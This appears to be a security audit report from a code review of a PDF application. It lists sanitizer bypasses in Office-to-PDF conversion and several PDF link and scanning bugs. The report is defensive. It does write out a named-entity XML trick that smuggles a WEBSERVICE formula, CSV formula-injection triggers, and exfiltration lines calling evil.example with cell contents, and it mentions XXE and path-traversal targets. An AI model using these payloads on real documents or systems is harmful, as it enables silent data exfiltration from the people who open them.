# T22 top-up — PDFBrick 1.1 round-3 bug hunt

**Pin:** dev-1.1 @ `26b671a` (`26b671a4e6aef31578a428f130ca049a0b50cbf1`, local clone `~/workspace/pdfbrick-review/repo`, detached, clean — verified with `git rev-parse HEAD` before starting).
**Method:** read-only, code reading only (no node_modules in the clone, no Windows box). Re-read all landed round-3 tables (h1–h9, t1–t21, gate-round3.md) plus the prior-round exclusion set; hunted the T21 veins (Office/ODF convert sanitizers end to end, copier/OCG entry points, layout rebuilds, drop re-checks). Where a mechanism turned on sanitizer or parser behaviour, it was checked by running the exact function logic in node with pdf-lib 1.17.1 (`/tmp/t22check`, from `/tmp/t20check/node_modules`) and, for the XML questions, against Python's `xml.etree` — labelled "verified in node" / "verified against a real XML parser". Everything else is labelled "checked in code".
**Result: 5 new — 0 C / 2 H / 0 M / 0 ML / 3 L.** Two new Highs, both sanitizer bypasses in the Office pre-conversion clean-up (the same class as T17-1/T18-1/T19-1/T19-2/T19-3/T21-1), plus three Lows (one overturns a T21 drop).

## Findings

### T22-1 — [H] A fetching Excel formula spelled with a named entity survives the pre-conversion clean-up — the `xl/*.xml` branch is the one branch with no DOCTYPE/entity refusal — VERIFIED IN NODE + REAL XML PARSER
`src/tools/convert/office-to-pdf.ts:60-88` (`offlineOoxml`, `xl` branch) + `:91-104` (`offlineBook`).

**Mechanism:** the `.rels` branch and the ODF branch both refuse any part carrying a DOCTYPE or ENTITY declaration (`/<!(DOCTYPE|ENTITY)/i` → "it has a part this cannot check for outside links, so it was not converted"). The `xl/*.xml` branch has no such check — it only refuses a part with a NUL byte in the first 64 bytes — and `offlineBook`'s `plain()` decodes only *numeric* character references (`&#87;`, `&#x57;`). A formula written with a *named* entity defined in an internal DTD subset is therefore never decoded and never matches `FETCHES`:

```xml
<!DOCTYPE worksheet [<!ENTITY W "WEBSERVICE">]>
… <c r="A1"><f>&W;("http://evil.example/x")</f><v>old</v></c> …
```

`FETCHES.test(plain("&W;(…"))` is false (`&W;` is not `WEBSERVICE`), so the `<f>` survives both the first pass and the shared-formula second pass (a shared master written this way never enters the `shared` set, so its slaves survive too). Any conformant XML parser expands the internal entity to the live formula text — internal-entity expansion is mandatory XML behaviour, not an optional feature.

**Verification:** the exact `offlineBook` logic run in node (`/tmp/t22check/verify-xl-entity.mjs`): a plain `WEBSERVICE(...)` formula is stripped (control); the `&W;` form **survives byte-identical**, with and without the DOCTYPE line in the string, and the shared-formula master *and* slave both survive. Python's `xml.etree` (expat) on the DOCTYPE form confirms the parsed `<f>` text is the live `WEBSERVICE("http://evil.example/x")` (`/tmp/t22check/verify-entity-parse.py`). The numeric-reference spelling of the same formula parses identically but *is* caught by the sanitizer (`plain()` decodes it) — the named-entity spelling is the hole.

**Why it matters:** same class and impact as T17-1/T18-1/T19-1 — a silent fetch on open via volatile `WEBSERVICE`, with cell contents exfiltratable in the URL (`WEBSERVICE("https://evil.example/?d="&A1)`), and no second layer: nothing in `src-tauri/src/office.rs` disables calculation or volatile recalculation (established by T20/T21), and the cleaned bytes go straight to Office via `office_to_pdf`.

**Residual uncertainty (stated plainly, same shape as T19-3's):** whether desktop Excel accepts a DOCTYPE with an internal-entity subset in a worksheet part. The XML evidence is that a conformant parser cannot distinguish the expanded form from a plain formula, and the OOXML XXE literature establishes that DOCTYPE+entity injection into `xl/worksheets/sheet1.xml` is a live technique against XML parsers reading these parts; the Excel-specific acceptance is the one step that needs a Windows run.

**Distinct from:** T17-1 (character references in `.rels` *attribute values* — a different branch, and a different encoding: numeric refs there, a named entity via a DTD here); T18-1 (CDATA *inside* `<f>` — a content encoding, not an entity); T21-1 (comments/PIs inside `<f>`); T19-1 (formula *elements* `offlineBook` never looks at — this is the one element it does handle, via a spelling its decoder never sees). The external-entity variant (`<!ENTITY xxe SYSTEM "file:///...">`) is NOT filed: whether modern desktop Excel resolves external entities could not be established from code reading, and is a different (XXE) question from the internal-entity expansion filed here.

### T22-2 — [H] A CSV cell with a fetching formula goes straight to Excel with no sanitizer at all — `=WEBSERVICE(...)` evaluates on open during conversion — CHECKED IN CODE + ESTABLISHED EXCEL BEHAVIOUR
`src/tools/convert/office-to-pdf.ts:7-26` (`convertWithOffice`), `src/office/own-pdf.ts:68-75` (`toPdf`), `src-tauri/src/office.rs:80,102` (Excel path).

**Mechanism:** `convertWithOffice` sanitizes HTML (`offlineHtml`), RTF (`offlineRtf`), and zip packages (`offlineOoxml` + `offlineOdf`). A `.csv` is none of those, so it passes through untouched — there is no CSV branch and no formula handling for it anywhere in the file. On desktop, `toPdf` tries Office *first* for every file, including `.csv` (only falling back to the app's own Sheets converter if Office fails), and `office.rs` routes `csv` to `EXCEL.EXE` with `Workbooks.Open(..., 0, $true)` (read-only, UpdateLinks=0). Nothing in that path disables calculation — and Excel evaluates a cell beginning with `=` as a formula when opening a CSV (the textbook CSV/formula injection, CWE-1236): `=WEBSERVICE("http://evil.example/x")` calculates on open, `WEBSERVICE` being volatile, so the fetch happens during `ExportAsFixedFormat` with no click and no prompt (the file is opened by automation from a local temp folder, so no Protected View). The fetch can carry cell contents out in the URL, as in T19-1. The `+`, `-` and `@` trigger spellings evaluate the same way, and Excel trims a leading space/tab before parsing, so those evasions need no sanitizer either — there is none to evade.

**The codebase knows the shape:** `src/office/delimited.ts:77` (`csvSafe`) neutralizes `=`-leading cells on *export* (H3-15 is about that guard missing a leading space), and hunters1 M20 is the export writing `=` cells unquoted. The import/conversion direction has no equivalent: a received CSV is converted with its formulas live.

**Scope:** the Office path only. The fallback path (Office absent/failing) lays the CSV out through the app's own Sheets converter (`spreadsheetToPdf`), whose formula engine implements no fetching function (no `WEBSERVICE` in `src/office/formula.ts` / `fn-catalog.ts` — only the static `FETCHES` regex in `src/bricks/workbook.ts`), so no fetch happens there. The LibreOffice path converts CSVs through Calc too, and Calc likewise treats `=` cells as formulas; the MS Excel path above is the certain one. The `.tsv` spelling is not in the desktop accept list, so it does not reach this path.

**Distinct from:** H3-15 and hunters1 M20 (both the *export* direction — the app writing a CSV that later executes in Excel; this is a received CSV the app itself hands to Excel for conversion); T19-1/T19-2 (fetching formulas inside *XML* — `<f>`/`<formula>`/`<definedName>` elements and ODF `table:formula` attributes — this is plain-text CSV with no sanitizer branch at all, a different file type and a different code path).

### T22-3 — [L] `destReader` destroys direct dict-form destinations — a project-PDF link loses its target entirely, instead of being re-pointed — VERIFIED IN NODE — OVERTURNS T21 DROP
`src/project/manifest.ts:243-274` (`destReader`, used by `projectPdf` `:163-197` and `readOutline` `:272`).

**Mechanism:** `destReader` calls `named(d)` on any destination that is not already an array (`:270`), *before* the dict-form check on `:271`. `named()` treats its argument as a destination *name*: for a dict input it builds a garbage key from `String(dict)` and looks it up in `/Dests` / the name tree, returning `null`. So a direct dict-form destination (`/Dest << /D [page /Fit] >>`, legal per PDF 32000 §12.3.2) comes back as `{ page: -1, goTo: true }` — and `projectPdf` then *deletes* the link's `/Dest`/`/A` (`:189-191`) and never re-points it, because `to.page >= 0` fails. The link survives `copyPages` with no destination at all: dead, not merely pointing at a stray copy. A bookmark with a dict-form destination goes the same way: `readOutline` gets `page: -1`, and `writeOutline` writes it as a title-only bookmark with neither `/Dest` nor `/A`.

**Verification** (`/tmp/t22check/verify-destreader.cjs`, pdf-lib 1.17.1): a 2-page source with three links to page 2 — direct dict-form, plain array, and a named destination resolving to a dict. The exact `destReader` logic returns `{page:-1, goTo:true}` for the dict-form link, `{page:1, goTo:true}` for the array control and `{page:1, goTo:true}` for the named→dict control (line 271 *does* work when `named()` returns a dict — i.e. only for named destinations). Simulating the `projectPdf` strip step on the dict-form link leaves it with neither `/Dest` nor `/A`.

**Overturn:** T21's drop ledger recorded "`destReader` dict-form destinations — handled: `manifest.ts:271` resolves `d.lookup(PDFName.of('D'))` when the destination is a dict. No finding". That is true only for the named→dict case; the direct-dict case never reaches `:271` because `named()` runs first and returns `null`. The drop's claim is retired for direct dict-form destinations.

**Distinct from:** T20-2 (`fixPageRefs` dict-form — same spelling, different function, and a different consequence: there the link is *left* pointing at the stray copy; here it is actively neutered), T20-3 (`readOutline` dict-form in `carry.ts`), T20-4 (`placeLinks` dict-form). Per the hunt's per-function precedent, filed separately; T14-6 is the numeric form in this same function.

### T22-4 — [L] Manifest `readOutline` keeps non-GoTo/URI bookmarks as dead title-only entries in project PDFs — CHECKED IN CODE
`src/project/manifest.ts:272-288` (`readOutline`), `:316-340` (`writeOutline`).

**Mechanism:** `readOutline` reads each bookmark's destination only through `destReader` (`/Dest` or `/A` GoTo) and its URI only through `webOf` (`/A` URI). A bookmark whose action is GoToR, /Named, Launch or GoToE gets `page: -1` and no `uri`, but — unlike `carry.ts`'s `moveOutline`, which drops such bookmarks — it is still pushed into the tree. `writeOutline` then writes it with a title and neither `/Dest` nor `/A`: a dead entry in the project PDF's outline that a reader shows but that opens nothing. (A GoToR bookmark in a source file arguably *should* survive as an external-file link; here it survives as nothing.)

**Distinct from:** T17-3 (the same action-type gap in `carry.ts` `readOutline`/`moveOutline` — extract/split/merge — where the bookmark is *dropped* entirely and its kids promoted; this is the project-PDF join, where the bookmark is *kept but dead* — a different function, a different symptom, and a different fix) and T17-9 (`placeLinks` dropping the same action types — links, not bookmarks). T14-6 is destination *forms* (numeric) in this same function, not action types.

### T22-5 — [L] `scanPage` never visits annotation appearance streams, so Detective, Rebuild, Print Doctor and the hidden-content check all miss pictures that live only in an appearance — CHECKED IN CODE
`src/core/content.ts:104-140` (`scanPage`, `run`).

**Mechanism:** `scanPage`'s `run()` is called once on the page's `Contents` stream and recurses only into `/Form` XObjects (depth < 4). It never reads any annotation's `/AP` appearance stream — the `/N` form stream where a stamp's or signature's drawn picture lives. A picture that exists only in an appearance is therefore absent from `scan.images` and from the `offPage` count for every consumer:
- PDF Detective (`src/inspect/detective.ts:177`) — the picture is not inventoried at all, and an appearance image drawn off-page is not counted as off-page;
- Rebuild picture extraction (`src/rebuild/extract.ts:380`) — the picture is not carried into the rebuilt Word/PowerPoint document;
- Print Doctor (`src/print/doctor.ts:136`) and the agent hidden-content check (`src/agent/hidden.ts:26`) — the same miss.

A signature appearance drawing a scanned-signature image is the ordinary trigger: the signature is visible in the reader, but no inventory in the app knows the picture is there.

**Distinct from:** H2-6 (redaction never looking inside `/AP` — the redaction path and its verification; this is the *scan* path and its four other consumers, and redaction is explicitly excluded here since H2-6 already covers it) and H2-9 (`scanPage`'s depth-4 cap inside Form XObjects — a different mechanism in the same function: recursion depth vs a stream class never entered). Narrow trigger (a picture living *only* in an appearance, not in page content), hence L.

## Checked and dropped (this sweep)

- **Manifest named destinations with escaped characters (`/Chapter#201`) — tested in node, NOT a finding.** Suspected that `destReader`'s `named()` (which builds its key from `String(PDFName)` instead of `decodeText()`, unlike `carry.ts`'s `named()`) would miss names containing a space. Disproved: `/tmp/t22check/verify-dest-name.cjs` — pdf-lib normalizes `PDFName.of("Chapter#201")` to the same name as `PDFName.of("Chapter 1")`, and the exact `destReader` logic resolves the link to page 1. No finding.
- **Manifest `writeOutline` root `Count` — same finding as T21-5, not filed separately.** `root.set(Count, top.count)` uses the same direct-children-only `count` T21-5 names; a fix to `build()`'s counting fixes the root too. Same mechanism, same fix.
- **Fill-many combined output dropping `/OCProperties` — within T20-1's scope, not filed.** T20-1 titles itself "Extract/split/merge (and bare-`copyPages` paths)" and T21's entry-point audit states all 11 `copyPages` sites are covered by T20-1/T20-7/T20-14–19, T21-2, T21-3 or the print-only path; fill-many's combine is a bare-`copyPages` path of the kind T20-1 claims. Not separately filed.
- **`.rels` `Target` with a leading control character via entity (`Target="&#x0A;http://…"`) — dropped, guessing.** The raw value starts with `&`, so the scheme test fails and the relationship survives; whether Office trims a leading newline when resolving the target could not be established from code reading. Same standard as T20's `<template>` drop.
- **RTF group head with a newline after `{` (`{\n\*\fldinst …}`) — dropped, same family as T20's drop.** `head()` would miss it, but it is the same unestablished Word-tolerance question as T20's dropped `{ \*\fldinst` (space after `{`). Not re-filed.
- **`offlineHtml` `<template>` contents — stands (T20).** `querySelectorAll('*')` does not descend into template contents, so an `<img src>` inside `<template>` keeps its address; whether Word fetches it during conversion remains unestablished. Not filed.
- **VML `<v:imagedata src="http://…">` direct URL — stands (T19).** Word fetch behaviour during conversion still unestablished, and the `.rels` form of a linked picture is neutralised. Not filed.
- **ODF DDE links (`<table:dde-link>`) — stands (T19).** LibreOffice link-update setting governs refresh; conversion-time behaviour unestablished. Not filed.
- **External entities (XXE) in `xl` parts — not filed.** Only the *internal*-entity variant is filed (T22-1); whether modern desktop Excel resolves external entities (`SYSTEM "file:///…"`) could not be established from code reading. Different question from the internal expansion filed here.
- **Binary `.xls`/`.doc` fetching formulas — not filed (documented limitation).** The file's own comment says the old binary formats "cannot be changed this way" and relies on the `office.rs` link-update settings, which do not disable calculation — an accepted, disclosed gap rather than a missed sanitizer bug. (The `.docx` Word-fields gap is T19-4; the binary formats are a different, explicitly acknowledged case.)
- **Part names with a `./` or leading-slash prefix (`./xl/worksheets/sheet1.xml`) dodging the `^xl\/` test — dropped, guessing.** Whether Excel normalizes such entry names when resolving parts could not be established from code reading.
- **`.rels` relative targets escaping the package (`Target="../../../secret.docx"`, no `TargetMode`) — dropped, guessing.** OPC resolution of above-root relative targets by Office could not be established; relative targets are how internal parts reference each other, and the sanitizer deliberately keeps them.

## Drop re-check

Re-read the "checked and dropped" sections of t1–t21 (and the t19/t20/t21 drop-re-check ledgers). **One overturn this sweep:** T21's "`destReader` dict-form destinations — handled" drop → T22-3 (the direct-dict case never reaches the line T21 cited, because `named()` runs first). The rest stand as recorded, including: T20's `offlineHtml` srcset bare-comma hole (Word ignores srcset), `<template>` contents, RTF `{ \*\fldinst` / bare `\fldinst`, ODF DDE, VML imagedata, `.rels` hyperlink-type suffix (safe direction); T19's compress `/OPI` (too narrow), `placeFields` `/XFA` (pdf-lib strips XFA on load); T18's redaction `/ActualText`-by-reference and tiling-pattern-text drops; T17's attach-duplicate-names and divide `keepOn` `/P` drops; T16's `fixPageRefs` blank-page reasoning as superseded by T20-17; T14/T16's merge `copyInfo`, poster, addToc and factory-combine drops. The T18 prefixed-`.rels` drop stays retired (T19-3); the T15/T16 compress image-dict drop stays retired (T17-12, T18-6, T18-7).

## Other files read end-to-end with no finding

- `src/tools/convert/office-to-pdf.ts` (full — except T22-1/T22-2; the `.rels` attribute reader, `offlineBook` shared-formula passes, `cleanLinks`/`inside`/`outside`, `offlineRtf` group scanner and `offlineHtml` DOMParser pass re-read line by line for further evasions)
- `src/core/carry.ts`, `src/core/place.ts`, `src/core/ops.ts`, `src/core/pages-more.ts`, `src/core/pages-tools.ts`, `src/core/content.ts` (full — except T22-5), `src/project/manifest.ts` (full — except T22-3/T22-4)
- `src/office/own-pdf.ts` (full — the Office-first routing behind T22-2), `src-tauri/src/office.rs` (Excel/Word/PowerPoint scripts re-read — nothing disables calculation or volatile recalculation, confirming T20/T21; `csv` routes to `EXCEL.EXE`)
- Greps: `copyPages`/`embedPages` entry points (11/3 — T21's audit stands; no new entry point); `convertWithOffice` callers (one: `toPdf`); `WEBSERVICE` in `src/office/` (only the static `FETCHES` regex — the app's own formula engine implements no fetching function); `GoToR` across hunters1–h8/workflow-studio (only T17-3/T17-9 plus the fixed Secure Export strip); `scanPage` consumers (detective, rebuild/extract, redact, print/doctor, agent/hidden).

## Areas covered this sweep

- All 28 landed round-3 tables re-read (h1–h9, t1–t21, gate-round3.md) plus the prior-round exclusion set.
- Office convert sanitizers end to end, next layer past T21: the `xl` branch's missing DOCTYPE/entity refusal (T22-1), the no-sanitizer CSV path (T22-2), `.rels` leading-control-char targets, `./`-prefixed part names, above-root relative targets, RTF newline-after-`{`, external entities (all dropped, see above).
- Copier/OCG/layout: all `copyPages`/`embedPages` entry points re-audited against T21's list (no new entry point); `destReader` dict-form (T22-3, overturning a T21 drop); manifest outline action types (T22-4); `scanPage` appearance streams (T22-5); fill-many `/OCProperties` (within T20-1, not filed); manifest root `Count` (within T21-5, not filed).
- High-or-above sweep: **two Highs found (T22-1, T22-2)** — both Office pre-conversion sanitizer bypasses, both verified the same way as the round's earlier Highs (exact function logic in node, plus a real XML parser / established spreadsheet behaviour where the claim turned on parsing). No Critical found.

## Count

- Critical: 0
- High: 2 (T22-1, T22-2)
- Medium: 0
- Medium-Low: 0
- Low: 3 (T22-3, T22-4, T22-5)
- **Total new: 5**
